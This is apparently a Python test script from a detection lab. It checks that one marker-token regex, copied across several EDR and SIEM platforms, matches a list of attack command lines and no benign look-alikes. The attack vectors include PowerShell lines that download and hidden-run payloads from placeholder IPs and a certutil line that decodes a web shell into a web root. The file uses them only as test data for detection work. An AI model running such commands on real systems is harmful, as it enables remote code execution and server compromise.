#!/usr/bin/env python3
"""aia01_marker_check.py - check every platform's copy of the AIA-01 marker regex against one set of command lines.

Part of the AIA test lab (synthetic, local, stdlib only; run with `python3 -I`). It reads the regex text out of each
platform file, approximates the engine with Python `re` (case-sensitive as shipped, and case-insensitive for Falcon,
whose IOA matching is assumed case-insensitive) and asserts: every ATTACK line matches, no BENIGN line matches.
Exit 1 on any failure. The vectors are the marker command lines of the attack scenarios plus look-alikes: 12 attack /
7 benign lines, plus (review 1) 6 mixed-case attack and 3 mixed-case benign lines - the command verb (echo,
Write-Output, Write-Host, whoami ... set /a) matches in any case; the sentinel-token constraint is unchanged.
"""
import os
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
PACK = os.path.dirname(HERE)

ATTACK = [  # the 9 sample attack lines (atk01/02/07/09) + the atk08 sandwich, the atk02 certutil line and the lab test
    r'cmd /c whoami & echo RCE: & set /a 7*191',
    r'cmd.exe /c whoami & echo NEMESIIS-END',
    r'cmd.exe /c net user & net localgroup administrators & echo ENDNMSS',
    r'powershell.exe -nop -c "Get-CimInstance Win32_LogicalDisk | Select-Object DeviceID,FreeSpace,Size; echo NemesIISEND-9c1f"',
    r'''powershell.exe -nop -w hidden -c "(New-Object Net.WebClient).DownloadFile('http://198.51.100.70/b.dat','C:\Windows\Temp\b.dat'); echo NEMESIIS-DL:OK"''',
    r'''powershell.exe -nop -w hidden -c "$p=$env:TEMP+'\r.bat'; (New-Object Net.WebClient).DownloadFile('http://198.51.100.70/r.bat',$p); Start-Process $p -WindowStyle Hidden; echo NEMESIIS-RUN:OK"''',
    r'cmd.exe /c echo 5f1c9a2e & whoami & echo 5f1c9a2e',
    r'powershell.exe -nop -w hidden -c "iwr http://198.51.100.88/v8agent.exe -OutFile C:\ProgramData\winsvc.exe; echo 5f1c9a2e"',
    r'cmd /c echo __AGT_START__ & whoami & echo __AGT_DONE__',
    r'cmd.exe /c echo a91f03 & whoami /all & echo a91f03',
    r'cmd.exe /c certutil -decode C:\Windows\TEMP\s.b64 C:\inetpub\wwwroot\upd.aspx & echo NEMESIIS-END',
    r'cmd /c echo AIA-TEST-START & whoami & echo AIA-TEST-END',
]
ATTACK_MIXED_CASE = [  # review 1: the command verb is matched case-insensitively (cmd and PowerShell are)
    r'CMD.EXE /C WHOAMI & ECHO NEMESIIS-END',
    r'powershell.exe -nop -c "hostname; WRITE-OUTPUT NEMESIIS-END"',
    r'powershell.exe -nop -c "whoami; write-host __AGT_DONE__"',
    r'cmd /c WhoAmI & Echo RCE: & SET /A 7*191',
    r'cmd /c Echo 5F1C9A2E & whoami & ECHO 5F1C9A2E',
    r'powershell -c "ipconfig; Write-OUTPUT ENDNMSS"',
]
BENIGN = [  # bn11's batch wrapper (the false positive that triggered the revision) + ordinary-word look-alikes
    r'cmd.exe /c echo Converting & "C:\Program Files\ExampleConv\conv.exe" C:\inetpub\wwwroot\app\App_Data\in\1.docx C:\inetpub\wwwroot\app\App_Data\out\1.pdf & echo Done',
    r'cmd /c echo Starting & app.exe & echo OK',
    r'cmd /c echo Added & copy a.txt b.txt & echo Done',
    r'cmd /c echo 2024 & run.bat & echo 100',
    r'cmd /c echo off & setlocal & call job.bat & endlocal',
    r'cmd /c copy WEEK_END.csv D:\out & echo Finished',
    r'cmd /c echo Build x64 & msbuild app.sln & echo 2fa',
]
BENIGN_MIXED_CASE = [  # the token constraint (UPPER/digit/_ sentinel shapes) is kept: ordinary words stay out in any case
    r'CMD.EXE /C ECHO Converting & conv.exe in.docx out.pdf & ECHO Done',
    r'powershell -c "Write-Output \'Done\'; WRITE-HOST Finished"',
    r'cmd /c ECHO OFF & call job.bat & ECHO Added',
]


def _read(rel):
    with open(os.path.join(PACK, rel), encoding="utf-8") as fh:
        return fh.read()


def _between(text, start, end):
    i = text.index(start)
    j = text.index(end, i)
    return text[i:j]


def kql_rule(rel, anchor):
    block = _between(_read(rel), anchor, "| extend HostKey" if rel.startswith("sentinel") else "| project")
    m = re.search(r'ProcessCommandLine matches regex @"((?:[^"]|"")*)"', block)
    return m.group(1).replace('""', '"')


def copies():
    out = []
    out.append(("defender KQL", kql_rule("microsoft/defender/aia_custom_detections.kql", "// ---- RULE AIA-01"), 0))
    out.append(("sentinel YAML", kql_rule("microsoft/sentinel/rules/AIA-01_MarkerTokenUnderWebWorker.yaml", "| where ProcessCommandLine matches regex"), 0))
    t = _read("crowdstrike/falcon_custom_ioa.md")
    sec = _between(t, "**MARKER**", "**CREDKEY**")
    blocks = re.findall(r"```\n(.*?)```", sec, re.S)
    full = blocks[0].strip()
    out.append(("falcon IOA (case-sens.)", full, 0))
    out.append(("falcon IOA (case-insens.)", full, re.I))
    halves = [ln.split(None, 1)[1] for ln in blocks[1].strip().splitlines()]
    out.append(("falcon IOA split (both)", "|".join("(%s)" % h for h in halves), re.I))
    t = _read("crowdstrike/aia_logscale.md")
    for k, ln in enumerate(l for l in t.splitlines() if "ENDNMSS" in l):
        m = re.search(r"/(.*ENDNMSS.*?)/(?:i\b)?(?:\s|\||$)", ln)
        out.append(("logscale #%d" % (k + 1), m.group(1).replace("\\/", "/"), 0))
    t = _read("fortinet/fortisiem/aia_rules_fortisiem.md")
    ln = next(l for l in t.splitlines() if l.startswith("MARKER "))
    out.append(("fortisiem", ln.split(None, 1)[1], 0))
    t = _read("sigma/aia01_web_worker_marker_command.yml")
    m = re.search(r"CommandLine\|re: '((?:[^']|'')*)'", t)
    out.append(("sigma", m.group(1).replace("''", "'"), 0))
    sys.path.insert(0, os.path.join(HERE, "emulations"))
    import importlib.util as iu
    sp = iu.spec_from_file_location("emu01", os.path.join(HERE, "emulations", "defender_AIA-01.py"))
    mod = iu.module_from_spec(sp)
    sp.loader.exec_module(mod)
    out.append(("testlab emulation", mod.MARKER.pattern, 0))
    # 2026-12-13: SentinelOne AIA-01 (S1QL `matches:matchcase '<Java regex>'`; a backslash escapes the next character)
    t = _read("sentinelone/aia_star_rules.md")
    sec = t[t.index("### AIA-01 "):t.index("### AIA-02 ")]
    m = re.search(r"tgt\.process\.cmdline matches:matchcase '((?:\\.|[^'\\])*)'", sec)
    out.append(("sentinelone S1QL", re.sub(r"\\(.)", r"\1", m.group(1)), 0))
    return out


# FortiEDR has no regex: its AIA-01 query is a Lucene wildcard approximation (fortinet/fortiedr/aia_fortiedr_queries.md). It must
# never hit a benign line; it may miss ONLY the lines whose sole marker is a random hex sentinel (documented gap).
HEX_ONLY = {r'cmd.exe /c echo 5f1c9a2e & whoami & echo 5f1c9a2e',
            r'powershell.exe -nop -w hidden -c "iwr http://198.51.100.88/v8agent.exe -OutFile C:\ProgramData\winsvc.exe; echo 5f1c9a2e"',
            r'cmd.exe /c echo a91f03 & whoami /all & echo a91f03', r'cmd /c Echo 5F1C9A2E & whoami & ECHO 5F1C9A2E'}


def fortiedr_check():
    sys.path.insert(0, os.path.join(HERE, "emulations"))
    import _fortiedr
    q = _fortiedr.MARKER
    if q not in _read("fortinet/fortiedr/aia_fortiedr_queries.md"):
        print("FAIL fortiedr Lucene: the AIA-01 marker clause is no longer in fortinet/fortiedr/aia_fortiedr_queries.md (drift)")
        return 1
    attack, benign = ATTACK + ATTACK_MIXED_CASE, BENIGN + BENIGN_MIXED_CASE
    miss = [a for a in attack if not _fortiedr.evaluate(q, {"Target.Process.CommandLine": a})]
    fp = [b for b in benign if _fortiedr.evaluate(q, {"Target.Process.CommandLine": b})]
    bad = [x for x in miss if x not in HEX_ONLY]
    ok = not bad and not fp
    print("%-4s %-26s attack %2d/%d  benign hits %d  (approximation: %d hex-only sentinel line(s) not expressible)" % (
        "PASS" if ok else "FAIL", "fortiedr Lucene (approx.)", len(attack) - len(miss), len(attack), len(fp),
        len(miss) - len(bad)))
    for x in bad:
        print("     MISS", x[:110])
    for x in fp:
        print("     FP  ", x[:110])
    return 0 if ok else 1


def main():
    bad = 0
    for name, pat, flags in copies():
        rx = re.compile(pat, flags)
        attack, benign = ATTACK + ATTACK_MIXED_CASE, BENIGN + BENIGN_MIXED_CASE
        miss = [a for a in attack if not rx.search(a)]
        fp = [b for b in benign if rx.search(b)]
        ok = not miss and not fp
        bad += 0 if ok else 1
        print("%-4s %-26s attack %2d/%d  benign hits %d" % ("PASS" if ok else "FAIL", name, len(attack) - len(miss),
                                                             len(attack), len(fp)))
        for x in miss:
            print("     MISS", x[:110])
        for x in fp:
            print("     FP  ", x[:110])
    bad += fortiedr_check()
    print("AIA-01 marker check:", "OK" if not bad else "%d FAILING" % bad)
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(main())
